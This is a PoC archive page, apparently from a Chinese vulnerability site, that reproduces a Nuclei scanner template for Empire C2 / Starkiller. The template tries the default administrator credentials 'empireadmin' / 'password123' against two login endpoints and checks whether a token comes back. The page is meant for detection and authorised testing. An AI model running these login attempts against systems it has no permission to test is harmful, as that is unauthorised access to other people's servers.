---
title: 'empirec2-default-login: Empire C2 / Starkiller Interface - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Empire C2
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/empire/empirec2-default-login.yaml
biupoc_url: https://poc.biu.life/ti/iQwFlDNvQ8TPpterpCMRlmHT3XRqYBhQ19HySI0_Tgg4QW5hhHzPfAOPfTA0KcsQEuyNrBRVnA2BtS9f1-klZgAPcIchNkez9Gyi2WNAaF-_JJJOjWyz
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/empire/empirec2-default-login.yaml
- https://s4e.io/tools/empire-c2-starkiller-interface-default-login-scanner
- https://bc-security.gitbook.io/empire-wiki/quickstart
- https://github.com/BC-SECURITY/empire-docs/blob/main/restful-api/README.md
- https://www.redpacketsecurity.com/an-introduction-to-starkiller/
- https://medium.com/@t2xv8/empire-for-pentesters-automating-post-exploitation-tasks-3a6ad61d317c
- https://bc-security.gitbook.io/empire-wiki/quickstart/server
- https://www.linkedin.com/pulse/starkiller-frontend-powershell-empire-nilesh-dalavi
- https://github.com/projectdiscovery/nuclei-templates/issues/12158
---

# empirec2-default-login: Empire C2 / Starkiller Interface - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iQwFlDNvQ8TPpterpCMRlmHT3XRqYBhQ19HySI0_Tgg4QW5hhHzPfAOPfTA0KcsQEuyNrBRVnA2BtS9f1-klZgAPcIchNkez9Gyi2WNAaF-_JJJOjWyz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Empire C2
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Empire C2 / Starkiller Default Administrator Credentials Discovered.

## PoC

```yaml
id: empirec2-default-login

info:
  name: Empire C2 / Starkiller Interface - Default Login
  author: clem9669,parzival
  severity: high
  description: |
    Empire C2 / Starkiller Default Administrator Credentials Discovered.
  reference:
    - https://github.com/BC-SECURITY/Empire
    - https://github.com/BC-SECURITY/empire-docs/blob/main/restful-api/README.md
  metadata:
    verified: true
    max-request: 2
  tags: default-login,empire,c2,intrusive,vuln

http:
  - raw:
      - |
        POST /token HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryoZwyedGcQU4FrcFV
        Accept: application/json, text/plain, */*

        ------WebKitFormBoundaryoZwyedGcQU4FrcFV
        Content-Disposition: form-data; name="username"

        {{username}}
        ------WebKitFormBoundaryoZwyedGcQU4FrcFV
        Content-Disposition: form-data; name="password"

        {{password}}
        ------WebKitFormBoundaryoZwyedGcQU4FrcFV--
      - |
        POST /api/admin/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - empireadmin
      password:
        - password123
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'access_token'
          - '{"token":".*"}'
        condition: or

      - type: word
        part: body
        words:
          - '"code":1001'
        negative: true

      - type: word
        part: content_type
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a004730450220203cd782ae03da7d5439318f034ae058334c55165828bafb8b894ca313db247e022100828b88a1b6e1764ba732a302dd8fdfc50fcbab9dded751e0acf55b6f9134cedb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_empirec2-default-login-empire-c2-starkiller-interface-default-login.yaml`](../../pocs/2025/2025_empirec2-default-login-empire-c2-starkiller-interface-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/empire/empirec2-default-login.yaml
- https://s4e.io/tools/empire-c2-starkiller-interface-default-login-scanner
- https://bc-security.gitbook.io/empire-wiki/quickstart
- https://github.com/BC-SECURITY/empire-docs/blob/main/restful-api/README.md
- https://www.redpacketsecurity.com/an-introduction-to-starkiller/
- https://medium.com/@t2xv8/empire-for-pentesters-automating-post-exploitation-tasks-3a6ad61d317c
- https://bc-security.gitbook.io/empire-wiki/quickstart/server
- https://www.linkedin.com/pulse/starkiller-frontend-powershell-empire-nilesh-dalavi
- https://github.com/projectdiscovery/nuclei-templates/issues/12158
